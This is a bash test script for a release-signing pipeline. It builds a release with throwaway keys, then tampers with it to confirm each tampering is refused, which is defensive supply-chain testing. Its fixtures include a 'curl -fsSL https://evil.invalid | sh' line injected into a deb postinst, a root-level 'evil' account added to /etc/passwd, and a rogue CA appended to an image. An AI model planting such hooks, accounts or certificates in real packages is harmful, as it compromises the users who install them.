#!/usr/bin/env bash
# Rehearses P2 (scripts/release-sign.sh) and P3 (publish.yml's checks and
# r2-upload.sh) end to end with throwaway keys and local stand-ins: a local
# registry:2 for the images, a temp directory for the draft release,
# nothing published. Then it tampers with the release in each way the
# design names and checks that every one is refused:
#   - a changed byte in one agent
#   - a modified postinst inside a deb with the same binary
#   - an extra Packages stanza, and a changed one (with Release regenerated)
#   - Release hashes that do not match a Packages file
#   - an image whose binary differs
#   - a tampered .sig, and a tampered InRelease
#   - a Pro bundle holding a license-shaped string
# plus a few more (SHA256SUMS, pool path, a Pro deb in main, a changed
# /sbin/tini or CA bundle in the central image, an image index in IMAGES,
# a Release field apt-index.sh never writes, files nobody signed in the
# draft or the Pro bundle, a tag tree other than this checkout). It also
# builds the Pro debs a second time with a different host gzip (as on the
# owner's Mac) and requires the same packages.
#
#   scripts/release/test-signing.sh              needs go1.27.1, node and npm,
#                                                python3, gpg, dpkg-deb,
#                                                apt-ftparchive, docker with
#                                                buildx
#   scripts/release/test-signing.sh --in-docker  runs itself in a container
#                                                with those tools (macOS; set
#                                                DOCKER_HOST for colima)
#
# Images are built for this host's architecture only (UPTIGHT_IMAGE_PLATFORMS),
# since Dockerfile.uptight's `apk add` needs emulation for the other one.
# Work files: build/test-signing/ (removed first).
set -euo pipefail

here=$(cd "$(dirname "$0")" && pwd)
repo=$(cd "$here/../.." && pwd)
REGISTRY_PORT=${REGISTRY_PORT:-5555}
REGISTRY_NAME=uptight-test-registry

if [ "${1:-}" = --in-docker ]; then
	shift
	gitdir=$(git -C "$repo" rev-parse --git-common-dir)
	gitdir=$(cd "$repo" && cd "$gitdir" && pwd)
	docker build -q -t uptight-test-signing - >/dev/null <<'EOF'
FROM docker:27-cli AS cli
FROM node:22-bookworm-slim AS node
FROM golang:1.27.1-bookworm
RUN apt-get update -qq && DEBIAN_FRONTEND=noninteractive apt-get install -y -qq --no-install-recommends \
      gnupg gpgv apt-utils dpkg-dev python3 xz-utils make ca-certificates curl >/dev/null \
    && rm -rf /var/lib/apt/lists/* \
    && git config --system --add safe.directory '*'
COPY --from=cli /usr/local/bin/docker /usr/local/bin/docker
COPY --from=cli /usr/local/libexec/docker/cli-plugins/docker-buildx /usr/local/libexec/docker/cli-plugins/docker-buildx
COPY --from=node /usr/local/bin/node /usr/local/bin/node
COPY --from=node /usr/local/lib/node_modules /usr/local/lib/node_modules
RUN ln -s ../lib/node_modules/npm/bin/npm-cli.js /usr/local/bin/npm
EOF
	exec docker run --rm --network host -v /var/run/docker.sock:/var/run/docker.sock \
		-v "$repo:$repo" -v "$gitdir:$gitdir:ro" -w "$repo" \
		-v uptight-test-signing-gocache:/root/.cache -v uptight-test-signing-gomod:/go/pkg/mod \
		uptight-test-signing "scripts/release/test-signing.sh" "$@"
fi

for t in go python3 gpg gpgv dpkg-deb apt-ftparchive docker npm; do
	command -v "$t" >/dev/null 2>&1 || { echo "test-signing: $t is not installed (try --in-docker)" >&2; exit 1; }
done

V=$(sed -n 's/^VERSION=//p' "$repo/Makefile")
PREV_V=0.12.0
W=$repo/build/test-signing
rm -rf "$W"
mkdir -p "$W"
W=$(cd "$W" && pwd)
export SOURCE_DATE_EPOCH=1764547200
ARCH=$(dpkg --print-architecture)
PREFIX=localhost:$REGISTRY_PORT/uptight-io
export UPTIGHT_IMAGE_PLATFORMS=linux/$ARCH
export GOTOOLCHAIN=local

say() { echo "" >&2; echo "### $*" >&2; }
fail() { echo "test-signing: FAIL: $*" >&2; exit 1; }

cleanup() {
	docker rm -f "$REGISTRY_NAME" >/dev/null 2>&1 || true
}
trap cleanup EXIT

say "throwaway keys"
KEYS=$W/keys
PUB=$("$repo/scripts/release-sign.sh" --make-test-keys "$KEYS")
export GNUPGHOME=$KEYS/gnupg
FPR=$(gpg --batch --with-colons --list-secret-keys | awk -F: '$1 == "fpr" { print $10; exit }')

say "CI's build: build-binaries.sh and build-debs.sh, with the test keys"
CI=$W/ci
RELEASE_PUBKEY=$PUB "$repo/scripts/release/build-binaries.sh" -o "$CI" "$V"
ARCHIVE_KEYRING=$KEYS/keyring.gpg "$repo/scripts/release/build-debs.sh" --docker -o "$W/debs" "$V" "$CI" >/dev/null
cp "$W/debs"/*.deb "$CI/"
reltool() { (cd "$repo" && go run scripts/release/reltool.go "$@"); }

# mkdeb DIR PKG VERSION ARCH FILE PATH: a minimal deb (an old release).
mkdeb() {
	local out=$1 pkg=$2 ver=$3 arch=$4 src=$5 dst=$6 d
	d=$(mktemp -d)
	mkdir -p "$d/DEBIAN" "$d/$(dirname "$dst")"
	cp "$src" "$d/$dst"
	cat >"$d/DEBIAN/control" <<EOF
Package: $pkg
Version: $ver
Architecture: $arch
Maintainer: Test <test@invalid>
Installed-Size: 100
Description: $pkg for the signing rehearsal
 A multi-line description.
EOF
	find "$d" -exec touch -h -d "@$SOURCE_DATE_EPOCH" {} +
	dpkg-deb --root-owner-group -Zgzip -b "$d" "$out/${pkg}_${ver}_${arch}.deb" >/dev/null
	rm -rf "$d"
}

say "the Pro build (a stand-in for uptight-pro's release-build.sh: the Community build, marked) and pro-debs.sh"
PRO=$W/pro
mkdir -p "$PRO/stage" "$W/tmp"
echo "Uptight Pro EULA (test)" >"$PRO/EULA"
cp "$CI/THIRD_PARTY_NOTICES" "$PRO/"
for a in amd64 arm64; do
	cp "$CI/stage/uptight-linux-$a" "$PRO/stage/uptight-linux-$a"
	printf 'pro edition\n' >>"$PRO/stage/uptight-linux-$a"
	d=$W/tmp/uptight-pro-$a
	mkdir -p "$d"
	cp "$PRO/stage/uptight-linux-$a" "$d/uptight"
	cp "$PRO/EULA" "$PRO/THIRD_PARTY_NOTICES" "$d/"
	reltool tar -C "$d" -o "$PRO/uptight-pro-$V-linux-$a.tar.gz" -mtime "$SOURCE_DATE_EPOCH" -prefix "uptight-pro-$V-linux-$a/"
done
cp -R "$CI/stage/uptight-web" "$PRO/stage/uptight-web"
echo "// pro pages" >"$PRO/stage/uptight-web/src/pro.js"
cp "$PRO/EULA" "$PRO/stage/uptight-web/EULA"
reltool tar -C "$PRO/stage/uptight-web" -o "$PRO/uptight-web-pro-$V.tar.gz" -mtime "$SOURCE_DATE_EPOCH" -prefix "uptight-web-pro-$V/"
(cd "$PRO" && sha256sum ./*.tar.gz EULA THIRD_PARTY_NOTICES | sed 's| \./| |') >"$PRO/SHA256SUMS-pro"
# --docker, as CI's pro-assemble and the owner's release-sign.sh run it.
"$here/pro-debs.sh" --docker "$V" "$W/debs" "$PRO" "$PRO" >/dev/null

say "the Pro debs again, with a host gzip that is not GNU's (the owner's Mac has Apple's)"
mkdir -p "$W/fakegzip" "$W/pro-mac"
cat >"$W/fakegzip/gzip" <<'EOF'
#!/bin/sh
# A host gzip whose output differs from GNU gzip -9n (level 1, a name).
exec /bin/gzip -1 "$@"
EOF
chmod 0755 "$W/fakegzip/gzip"
PATH=$W/fakegzip:$PATH "$here/pro-debs.sh" --docker "$V" "$W/debs" "$PRO" "$W/pro-mac" >/dev/null
for d in "$PRO"/*+pro1_*.deb; do
	cmp -s "$d" "$W/pro-mac/${d##*/}" || {
		diff <("$here/deb-manifest.sh" "$d") <("$here/deb-manifest.sh" "$W/pro-mac/${d##*/}") >&2 || true
		fail "${d##*/} depends on the host's gzip"
	}
done
echo "  the Pro debs do not depend on the host's gzip" >&2

# release DIR regenerates dists/stable/Release as apt-index.sh does.
release() {
	local d=$1/dists/stable
	rm -f "$d/Release" "$d/InRelease" "$d/Release.gpg"
	(cd "$1" && apt-ftparchive -o APT::FTPArchive::MD5=false -o APT::FTPArchive::SHA1=false \
		-o APT::FTPArchive::Release::Origin=Uptight -o APT::FTPArchive::Release::Label=Uptight \
		-o APT::FTPArchive::Release::Suite=stable -o APT::FTPArchive::Release::Codename=stable \
		-o "APT::FTPArchive::Release::Components=main pro" -o "APT::FTPArchive::Release::Architectures=amd64 arm64 armhf" \
		-o "APT::FTPArchive::Release::Description=Uptight monitoring (https://uptight.io)" \
		-o APT::FTPArchive::Release::Acquire-By-Hash=yes release dists/stable) >"$W/Release.tmp"
	mv "$W/Release.tmp" "$d/Release"
}

say "the previous signed index ($PREV_V), by apt-index.sh --first"
PREV=$W/previous
mkdir -p "$W/prev-debs" "$PREV"
mkdeb "$W/prev-debs" uptight-agent "$PREV_V-0uptight1" amd64 "$CI/uptight-agent-$V-linux-amd64" usr/bin/uptight-agent
"$here/apt-index.sh" -o "$W/prev-index.tar" --first --keyring "$KEYS/keyring.gpg" --main "$W/prev-debs"
"$here/verify-release.sh" untar "$W/prev-index.tar" "$PREV"
gpg --batch --yes --local-user "$FPR!" --clearsign -o "$PREV/dists/stable/InRelease" "$PREV/dists/stable/Release"

say "CI's apt index: apt-index.sh --prev (the previous stanzas carried, the new debs added)"
mkdir -p "$W/pro-debs"
cp "$PRO"/*.deb "$W/pro-debs/"
"$here/apt-index.sh" -o "$W/apt-index.tar" --prev "$PREV/dists/stable" --keyring "$KEYS/keyring.gpg" \
	--main "$W/debs" --pro "$W/pro-debs"
IDX=$W/index
"$here/verify-release.sh" untar "$W/apt-index.tar" "$IDX"
make_index_tar() { (cd "$1" && tar --owner=0 --group=0 --numeric-owner -cf "$2" dists pool.txt); }

say "images: the release Dockerfiles, $ARCH, pushed by digest to a local registry:2"
docker rm -f "$REGISTRY_NAME" >/dev/null 2>&1 || true
docker run -d --name "$REGISTRY_NAME" -p "127.0.0.1:$REGISTRY_PORT:5000" registry:2 >/dev/null
for _ in 1 2 3 4 5 6 7 8 9 10; do curl -fs "http://localhost:$REGISTRY_PORT/v2/" >/dev/null && break; sleep 1; done
IMAGES=$W/IMAGES
: >"$IMAGES"
# build_image KIND EDITION CONTEXT: pushes and records the digest.
build_image() {
	local kind=$1 ed=$2 ctx=$3 tag dig
	tag=$PREFIX/$kind:test-$ed-$ARCH
	docker buildx build -q --platform "linux/$ARCH" -f "$repo/deploy/release/Dockerfile.$kind" \
		--build-context "release=$ctx" --build-arg "EDITION=$ed" --build-arg "VERSION=$V" \
		--provenance=false --sbom=false --load -t "$tag" "$repo" >/dev/null
	docker push -q "$tag" >/dev/null
	dig=$(docker image inspect --format '{{range .RepoDigests}}{{println .}}{{end}}' "$tag" | sed -n "s|^$PREFIX/$kind@||p" | awk 'NR == 1')
	[ -n "$dig" ] || fail "no digest for $tag"
	echo "$PREFIX/$kind $ed linux/$ARCH $dig" >>"$IMAGES"
	echo "  $kind $ed $dig" >&2
}
image_context() {
	local src=$1 lic=$2 ctx
	ctx=$W/ctx-$(basename "$src")
	rm -rf "$ctx"
	mkdir -p "$ctx/doc"
	cp "$src/stage/uptight-linux-$ARCH" "$ctx/uptight-linux-$ARCH"
	cp -R "$src/stage/uptight-web" "$ctx/web"
	cp "$lic" "$ctx/doc/LICENSE"
	cp "$src/THIRD_PARTY_NOTICES" "$ctx/doc/THIRD_PARTY_NOTICES"
	echo "$ctx"
}
CTX_C=$(image_context "$CI" "$repo/LICENSE")
CTX_P=$(image_context "$PRO" "$PRO/EULA")
for k in uptight uptight-web; do
	build_image "$k" community "$CTX_C"
	build_image "$k" pro "$CTX_P"
done

say "CI's draft release and the owner's local rebuild"
DRAFT=$W/draft
mkdir -p "$DRAFT"
find "$CI" -maxdepth 1 -type f -exec cp {} "$DRAFT/" \;
cp "$IMAGES" "$DRAFT/IMAGES"
make_index_tar "$IDX" "$DRAFT/apt-index-$V.tar"
# flat_tar OUT DIR: the regular files directly in DIR, as the Pro bundle.
flat_tar() { (cd "$2" && find . -maxdepth 1 -type f -printf '%P\n' | LC_ALL=C sort | tar --owner=0 --group=0 -cf "$1" -T -); }
flat_tar "$DRAFT/uptight-pro-bundle-$V.tar" "$PRO"
echo '{"note": "CI manifest, never trusted"}' >"$DRAFT/manifest.json"
LOCAL=$W/local
cp -R "$CI" "$LOCAL"

# sign NAME DRAFT [extra release-sign options]: runs P2 on a draft copy.
sign() {
	local name=$1 draft=$2
	shift 2
	"$repo/scripts/release-sign.sh" --test-keys "$KEYS" --tree "$repo" --local-rebuild "$LOCAL" --pro-rebuild "$PRO" \
		--from "$draft" --previous "$PREV" --image-prefix "$PREFIX" --work "$W/sign-$name" --no-upload "$@" "$V"
}
# expect_refused NAME PATTERN DRAFT: P2 must fail, saying PATTERN.
PASSED=0
expect_refused() {
	local name=$1 pattern=$2 draft=$3 log=$W/$1.log
	shift 3
	say "negative: $name"
	if sign "$name" "$draft" "$@" >"$log" 2>&1; then
		tail -n 30 "$log" >&2
		fail "$name: release-sign.sh accepted it"
	fi
	grep -q -- "$pattern" "$log" || { tail -n 30 "$log" >&2; fail "$name: refused, but not for '$pattern'"; }
	grep -m 2 -- "$pattern" "$log" | sed 's/^/  refused: /' >&2
	PASSED=$((PASSED + 1))
}
copy_draft() { rm -rf "$W/d-$1"; cp -R "$DRAFT" "$W/d-$1"; echo "$W/d-$1"; }

say "positive: the untampered release is signed"
sign ok "$DRAFT" || fail "release-sign.sh refused the untampered release"
OUT=$W/sign-ok/out
test -s "$OUT/SHA256SUMS.asc" && test -s "$OUT/apt-signatures-$V.tar" && test -s "$OUT/uptight-agent-$V-linux-amd64.sig" ||
	fail "release-sign.sh left no signatures"
grep -q "image:pro:linux/$ARCH:$PREFIX/uptight-web" "$OUT/SHA256SUMS" || fail "SHA256SUMS has no image digests"

# The draft as publish.yml downloads it after the owner's upload.
PUB_DIR=$W/published
mkdir -p "$PUB_DIR"
cp "$DRAFT"/* "$PUB_DIR/"
cp "$OUT"/* "$PUB_DIR/"
mkdir -p "$W/published-pro"
"$here/verify-release.sh" untar "$PUB_DIR/uptight-pro-bundle-$V.tar" "$W/published-pro"
UR=$W/sign-ok/bin/uptight-release
say "P3: publish.yml's checks"
"$here/verify-release.sh" signed --version "$V" --dir "$PUB_DIR" --pro-dir "$W/published-pro" --pub "$PUB" --keyring "$KEYS/keyring.gpg" \
	--uptight-release "$UR" --plan "$W/plan" --images-out "$W/signed-images" || fail "P3 refused the signed release"
[ "$(sort "$W/signed-images")" = "$(sort "$IMAGES")" ] || fail "P3's image list is not IMAGES"
grep -q "pool/pro/u/uptight/uptight_$V-0uptight1+pro1_amd64.deb" "$W/plan" || fail "the upload plan has no Pro deb"
say "P3: r2-upload.sh order (DRY_RUN)"
mkdir -p "$W/apt-pub"
"$here/verify-release.sh" untar "$PUB_DIR/apt-index-$V.tar" "$W/apt-pub"
"$here/verify-release.sh" untar "$PUB_DIR/apt-signatures-$V.tar" "$W/apt-pub"
DRY_RUN=1 "$here/r2-upload.sh" apt --bucket uptight-test --index "$W/apt-pub" --plan "$W/plan" >"$W/upload.log"
DRY_RUN=1 "$here/r2-upload.sh" downloads --bucket uptight-test --version "$V" --dir "$PUB_DIR" --pro-dir "$W/published-pro" >>"$W/upload.log"
first_dists=$(awk '/dists\// { print NR; exit }' "$W/upload.log")
last_pool=$(grep -n ' s3://uptight-test/pool/' "$W/upload.log" | tail -n 1 | cut -d: -f1)
inrelease=$(grep -n 'dists/stable/InRelease' "$W/upload.log" | cut -d: -f1)
last_apt=$(grep -n 'dists/' "$W/upload.log" | tail -n 1 | cut -d: -f1)
[ "$last_pool" -lt "$first_dists" ] && [ "$inrelease" = "$last_apt" ] || fail "r2-upload.sh order: pool, dists, InRelease last"
grep -q "uptight-agent/$V/uptight-agent-$V-linux-amd64.sig" "$W/upload.log" || fail "no .sig upload"
grep -q "pro/$V/uptight-pro-$V-linux-amd64.tar.gz" "$W/upload.log" || fail "no Pro tarball upload"
! grep -q "uptight/$V/uptight-pro-bundle" "$W/upload.log" || fail "the Pro bundle would be published"
# Exactly the signed files: SHA256SUMS's names (debs aside), the agents'
# .sig, SHA256SUMS and SHA256SUMS.asc; nothing CI made.
want=$(
	awk '$2 !~ /^image:/ && $2 !~ /\.deb$/ { n = $2; if (n ~ /^pro\//) print "pro/'"$V"'/" substr(n, 5); else if (n ~ /^uptight-agent-/) { print "uptight-agent/'"$V"'/" n; print "uptight-agent/'"$V"'/" n ".sig" } else print "uptight/'"$V"'/" n }' "$PUB_DIR/SHA256SUMS"
	echo "uptight/$V/SHA256SUMS"
	echo "uptight/$V/SHA256SUMS.asc"
)
got=$(grep -v ' s3://uptight-test/\(pool\|dists\)/' "$W/upload.log" | sed -n 's|^put s3://uptight-test/\([^ ]*\) .*|\1|p')
[ "$(echo "$want" | LC_ALL=C sort)" = "$(echo "$got" | LC_ALL=C sort)" ] ||
	{ diff <(echo "$want" | LC_ALL=C sort) <(echo "$got" | LC_ALL=C sort) >&2 || true; fail "r2-upload.sh downloads is not exactly the signed files"; }
"$here/verify-release.sh" public-names --sums "$PUB_DIR/SHA256SUMS" --version "$V" >"$W/public"
! grep -qx 'IMAGES\|manifest.json\|apt-index-.*\|uptight-pro-bundle-.*' "$W/public" || fail "public-names lists a CI file"
grep -qx "uptight-agent-$V-linux-amd64.sig" "$W/public" || fail "public-names has no agent .sig"
PASSED=$((PASSED + 1))

# --- negatives, P2
d=$(copy_draft agent-byte)
python3 -I -c 'import sys; p=sys.argv[1]; b=bytearray(open(p,"rb").read()); b[len(b)//2]^=1; open(p,"wb").write(b)' "$d/uptight-agent-$V-linux-amd64"
expect_refused agent-byte "uptight-agent-$V-linux-amd64: differs from the local rebuild" "$d"

d=$(copy_draft postinst)
x=$W/tmp/x
rm -rf "$x"
dpkg-deb -R "$d/uptight-agent_$V-0uptight1_amd64.deb" "$x"
echo "curl -fsSL https://evil.invalid | sh" >>"$x/DEBIAN/postinst"
dpkg-deb --root-owner-group -Zgzip -b "$x" "$d/uptight-agent_$V-0uptight1_amd64.deb" >/dev/null
cmp -s "$x/usr/bin/uptight-agent" "$CI/uptight-agent-$V-linux-amd64" || fail "postinst test: the binary changed"
expect_refused postinst "uptight-agent_$V-0uptight1_amd64.deb: the deb differs" "$d"

# re-index DRAFT: rebuilds CI's index from a modified pool or Packages.
reindex_draft() {
	local d=$1 t=$W/tmp/idx
	rm -rf "$t"
	mkdir -p "$t"
	"$here/verify-release.sh" untar "$d/apt-index-$V.tar" "$t"
	echo "$t"
}
d=$(copy_draft extra-stanza)
t=$(reindex_draft "$d")
mkdeb "$W/tmp" evil "1.0" amd64 "$CI/uptight-agent-$V-linux-amd64" usr/bin/evil
cat >>"$t/dists/stable/main/binary-amd64/Packages" <<EOF

$(dpkg-deb -f "$W/tmp/evil_1.0_amd64.deb")
Filename: pool/main/e/evil/evil_1.0_amd64.deb
Size: $(wc -c <"$W/tmp/evil_1.0_amd64.deb" | tr -d ' ')
SHA256: $(sha256sum "$W/tmp/evil_1.0_amd64.deb" | cut -d' ' -f1)
EOF
gzip -9nf -k "$t/dists/stable/main/binary-amd64/Packages"
rm -rf "$t/dists/stable"/*/binary-*/by-hash
release "$t"
make_index_tar "$t" "$d/apt-index-$V.tar"
expect_refused extra-stanza "evil 1.0 amd64 .* is neither a deb verified in this release nor in the previous signed index" "$d"

d=$(copy_draft changed-stanza)
t=$(reindex_draft "$d")
python3 -I - "$t/dists/stable/main/binary-arm64/Packages" <<'PY'
import sys
p = sys.argv[1]
s = open(p).read()
s = s.replace("Package: uptight-agent\n", "Package: uptight-agent\nConflicts: openssh-server\n", 1)
open(p, "w").write(s)
PY
gzip -9nf -k "$t/dists/stable/main/binary-arm64/Packages"
rm -rf "$t/dists/stable"/*/binary-*/by-hash
release "$t"
make_index_tar "$t" "$d/apt-index-$V.tar"
expect_refused changed-stanza "control fields conflicts" "$d"

d=$(copy_draft release-hash)
t=$(reindex_draft "$d")
sed -i '0,/^Description: /s/^Description: /Description: x/' "$t/dists/stable/main/binary-amd64/Packages"
make_index_tar "$t" "$d/apt-index-$V.tar"
expect_refused release-hash "main/binary-amd64/Packages is .* bytes, Release says\|does not match its" "$d"

# sha512_draft NAME VERSION: a draft whose amd64 stanza of uptight-agent
# VERSION has a wrong SHA512 (apt trusts the strongest hash), Release
# regenerated to match.
sha512_draft() {
	local d t
	d=$(copy_draft "$1")
	t=$(reindex_draft "$d")
	python3 -I - "$t/dists/stable/main/binary-amd64/Packages" "$2" <<'PY'
import re, sys
p, ver = sys.argv[1], sys.argv[2]
paras = open(p).read().split("\n\n")
for i, para in enumerate(paras):
    if "Package: uptight-agent\n" in para and "\nVersion: %s\n" % ver in para:
        paras[i] = re.sub(r"^SHA512: [0-9a-f]+$", "SHA512: " + "0" * 128, para, flags=re.M)
        break
else:
    sys.exit("no uptight-agent %s stanza" % ver)
open(p, "w").write("\n\n".join(paras))
PY
	gzip -9nf -k "$t/dists/stable/main/binary-amd64/Packages"
	rm -rf "$t/dists/stable"/*/binary-*/by-hash
	release "$t"
	make_index_tar "$t" "$d/apt-index-$V.tar"
	echo "$d"
}
d=$(sha512_draft sha512 "$V-0uptight1")
expect_refused sha512 "does not match .*SHA512" "$d"
d=$(sha512_draft prev-stanza "$PREV_V-0uptight1")
expect_refused prev-stanza "drops or changes 1 stanza(s) of the previous index" "$d"

d=$(copy_draft pro-in-main)
t=$(reindex_draft "$d")
# The Pro uptight under main: it would outrank Community for every host.
deb=$PRO/uptight_$V-0uptight1+pro1_amd64.deb
{
	echo ""
	dpkg-deb -f "$deb"
	echo "Filename: pool/main/u/uptight/${deb##*/}"
	echo "Size: $(wc -c <"$deb" | tr -d ' ')"
	echo "SHA256: $(sha256sum "$deb" | cut -d' ' -f1)"
} >>"$t/dists/stable/main/binary-amd64/Packages"
gzip -9nf -k "$t/dists/stable/main/binary-amd64/Packages"
rm -rf "$t/dists/stable"/*/binary-*/by-hash
release "$t"
make_index_tar "$t" "$d/apt-index-$V.tar"
expect_refused pro-in-main "it is a pro deb in component main" "$d"

d=$(copy_draft image-binary)
ctx=$W/ctx-evil
cp -R "$CTX_C" "$ctx"
printf 'tampered\n' >>"$ctx/uptight-linux-$ARCH"
grep -v "^$PREFIX/uptight community " "$d/IMAGES" >"$d/IMAGES.new"
mv "$d/IMAGES.new" "$d/IMAGES"
IMAGES_SAVE=$IMAGES
IMAGES=$d/IMAGES
build_image uptight community "$ctx"
IMAGES=$IMAGES_SAVE
expect_refused image-binary "/usr/local/bin/uptight is not the local" "$d"

d=$(copy_draft image-extra)
mkdir -p "$W/extra-ctx"
cat >"$W/extra-ctx/Dockerfile.extra" <<EOF
FROM $(sed -n "s|^\($PREFIX/uptight-web\) pro linux/$ARCH \(sha256:.*\)|\1@\2|p" "$IMAGES")
USER 0
COPY Dockerfile.extra /usr/local/bin/node-helper
USER 1000:1000
EOF
docker buildx build -q --provenance=false --sbom=false --load -f "$W/extra-ctx/Dockerfile.extra" -t "$PREFIX/uptight-web:extra" "$W/extra-ctx" >/dev/null
docker push -q "$PREFIX/uptight-web:extra" >/dev/null
dig=$(docker image inspect --format '{{range .RepoDigests}}{{println .}}{{end}}' "$PREFIX/uptight-web:extra" | sed -n "s|^$PREFIX/uptight-web@||p" | awk 'NR == 1')
sed -i "s|^\($PREFIX/uptight-web pro linux/$ARCH\) .*|\1 $dig|" "$d/IMAGES"
expect_refused image-extra "/usr/local/bin/node-helper is neither in the base image" "$d"

d=$(copy_draft license)
lic="uptight-1.$(python3 -I -c 'import base64, os; print(base64.urlsafe_b64encode(os.urandom(30)).decode().rstrip("="))').$(python3 -I -c 'import base64, os; print(base64.urlsafe_b64encode(os.urandom(60)).decode().rstrip("="))')"
t=$W/tmp/lic
rm -rf "$t" "$W/pro-lic"
mkdir -p "$t"
"$here/verify-release.sh" untar "$d/uptight-pro-bundle-$V.tar" "$t"
# Add a .env holding the key to the Pro web tarball, without extracting it.
python3 -I - "$t/uptight-web-pro-$V.tar.gz" "uptight-web-pro-$V/.env" "UPTIGHT_LICENSE=$lic" <<'PY'
import io, sys, tarfile
path, name, text = sys.argv[1], sys.argv[2], (sys.argv[3] + "\n").encode()
src = io.BytesIO(open(path, "rb").read())
with tarfile.open(fileobj=src, mode="r:gz") as tin, tarfile.open(path, "w:gz") as tout:
    for m in tin.getmembers():
        tout.addfile(m, tin.extractfile(m) if m.isreg() else None)
    ti = tarfile.TarInfo(name)
    ti.size = len(text)
    ti.mode = 0o644
    tout.addfile(ti, io.BytesIO(text))
PY
flat_tar "$d/uptight-pro-bundle-$V.tar" "$t"
expect_refused license "a license key" "$d"

d=$(copy_draft ci-signature)
cp "$OUT/uptight-agent-$V-linux-amd64.sig" "$d/"
expect_refused ci-signature "only the owner signs" "$d"

d=$(copy_draft extra-index)
cp "$d/apt-index-$V.tar" "$d/apt-index-x.tar"
expect_refused extra-index "apt-index-x.tar is in CI's release but not in the local rebuild" "$d"

d=$(copy_draft bundle-sums)
t=$W/tmp/bsums
rm -rf "$t"
mkdir -p "$t"
"$here/verify-release.sh" untar "$d/uptight-pro-bundle-$V.tar" "$t"
echo "0000000000000000000000000000000000000000000000000000000000000000  uptight-pro-$V-linux-amd64.tar.gz" >"$t/SHA256SUMS"
flat_tar "$d/uptight-pro-bundle-$V.tar" "$t"
expect_refused bundle-sums "pro bundle: SHA256SUMS is in CI's release but not in the local rebuild" "$d"

d=$(copy_draft release-field)
t=$(reindex_draft "$d")
python3 -I - "$t/dists/stable/Release" <<'PY'
import sys
p = sys.argv[1]
s = open(p).read()
open(p, "w").write(s.replace("Suite: stable\n", "Suite: stable\nNotAutomatic: yes\nButAutomaticUpgrades: yes\n", 1))
PY
make_index_tar "$t" "$d/apt-index-$V.tar"
expect_refused release-field "Release has a field NotAutomatic" "$d"

d=$(copy_draft release-origin)
t=$(reindex_draft "$d")
sed -i 's/^Origin: Uptight$/Origin: Ubuntu/' "$t/dists/stable/Release"
make_index_tar "$t" "$d/apt-index-$V.tar"
expect_refused release-origin "Release: Origin is 'Ubuntu'" "$d"

# image_variant NAME DOCKERFILE-LINES: a central community image built on
# CI's, with the given changes, in place of CI's in IMAGES.
image_variant() {
	local name=$1 lines=$2 d dig src
	d=$(copy_draft "$name")
	src=$(sed -n "s|^\($PREFIX/uptight\) community linux/$ARCH \(sha256:.*\)|\1@\2|p" "$IMAGES")
	mkdir -p "$W/variant-ctx"
	printf 'FROM %s\nUSER 0\n%s\nUSER 10001:10001\n' "$src" "$lines" >"$W/variant-ctx/Dockerfile.$name"
	cp "$CTX_C/uptight-linux-$ARCH" "$W/variant-ctx/evil-bin"
	docker buildx build -q --provenance=false --sbom=false --load -f "$W/variant-ctx/Dockerfile.$name" -t "$PREFIX/uptight:$name" "$W/variant-ctx" >/dev/null
	docker push -q "$PREFIX/uptight:$name" >/dev/null
	dig=$(docker image inspect --format '{{range .RepoDigests}}{{println .}}{{end}}' "$PREFIX/uptight:$name" | sed -n "s|^$PREFIX/uptight@||p" | awk 'NR == 1')
	sed -i "s|^\($PREFIX/uptight community linux/$ARCH\) .*|\1 $dig|" "$d/IMAGES"
	echo "$d"
}
# PID 1: tini replaced (the same bytes as another file, mode kept).
d=$(image_variant tini 'COPY --chmod=0755 evil-bin /sbin/tini')
expect_refused tini "/sbin/tini is not the file of the verified Alpine package tini-" "$d"
d=$(image_variant git 'RUN printf "\\n# x\\n" >>/usr/bin/git')
expect_refused git "/usr/bin/git is not the file of the verified Alpine package git-" "$d"
d=$(image_variant rogue-ca 'RUN printf "rogue CA\\n" >>/etc/ssl/certs/ca-certificates.crt')
expect_refused rogue-ca "/etc/ssl/certs/ca-certificates.crt differs from the pinned base image" "$d"
d=$(image_variant lib 'COPY evil-bin /usr/lib/libevil.so')
expect_refused lib "/usr/lib/libevil.so is neither in the base image" "$d"
d=$(image_variant account 'RUN echo "evil:x:0:0::/root:/bin/sh" >>/etc/passwd')
expect_refused account "/etc/passwd is not the base image's with only the uptight account added" "$d"

# An index in IMAGES: the good image plus another platform, which P2
# would never look at.
d=$(copy_draft index)
src=$(sed -n "s|^\($PREFIX/uptight\) community linux/$ARCH \(sha256:.*\)|\1@\2|p" "$IMAGES")
other=$(sed -n "s|^\($PREFIX/uptight-web\) community linux/$ARCH \(sha256:.*\)|\1@\2|p" "$IMAGES")
docker buildx imagetools create -t "$PREFIX/uptight:index" "$src" "$PREFIX/uptight@${other#*@}" >/dev/null 2>&1 ||
	docker buildx imagetools create -t "$PREFIX/uptight:index" "$src" >/dev/null
dig=sha256:$(docker buildx imagetools inspect --raw "$PREFIX/uptight:index" | sha256sum | cut -d' ' -f1)
sed -i "s|^\($PREFIX/uptight community linux/$ARCH\) .*|\1 $dig|" "$d/IMAGES"
expect_refused index "not a single-platform image manifest" "$d"

# The tag's tree, not this checkout: a tree whose docker-init.sh differs
# from the one in CI's image (and this checkout's) must fail the image
# check, so the check reads --tree, not the script's own directory.
say "a tag tree other than this checkout"
TT=$W/tagtree
rm -rf "$TT"
mkdir -p "$TT"
(cd "$repo" && tar --exclude=./build --exclude=./web/node_modules --exclude=./.git -cf - .) | tar -C "$TT" -xf -
echo "# a later change" >>"$TT/deploy/release/docker-init.sh"
log=$W/tagtree.log
if "$repo/scripts/release-sign.sh" --test-keys "$KEYS" --tree "$TT" --local-rebuild "$LOCAL" --pro-rebuild "$PRO" \
	--from "$DRAFT" --previous "$PREV" --image-prefix "$PREFIX" --work "$W/sign-tagtree" --no-upload "$V" >"$log" 2>&1; then
	tail -n 30 "$log" >&2
	fail "tagtree: release-sign.sh compared the images with its own checkout, not --tree"
fi
grep -q "/usr/local/bin/docker-init.sh is not the local" "$log" || { tail -n 30 "$log" >&2; fail "tagtree: refused, but not for docker-init.sh"; }
echo "  refused: $(grep -m 1 'docker-init.sh is not the local' "$log")" >&2
PASSED=$((PASSED + 1))

# --- negatives, P3 (publish.yml's checks on the signed release)
p3_refused() {
	local name=$1 pattern=$2 dir=$3 log=$W/$1.log
	say "negative (P3): $name"
	if "$here/verify-release.sh" signed --version "$V" --dir "$dir" --pro-dir "${PRO_DIR_P3:-$W/published-pro}" --pub "$PUB" \
		--keyring "$KEYS/keyring.gpg" --uptight-release "$UR" >"$log" 2>&1; then
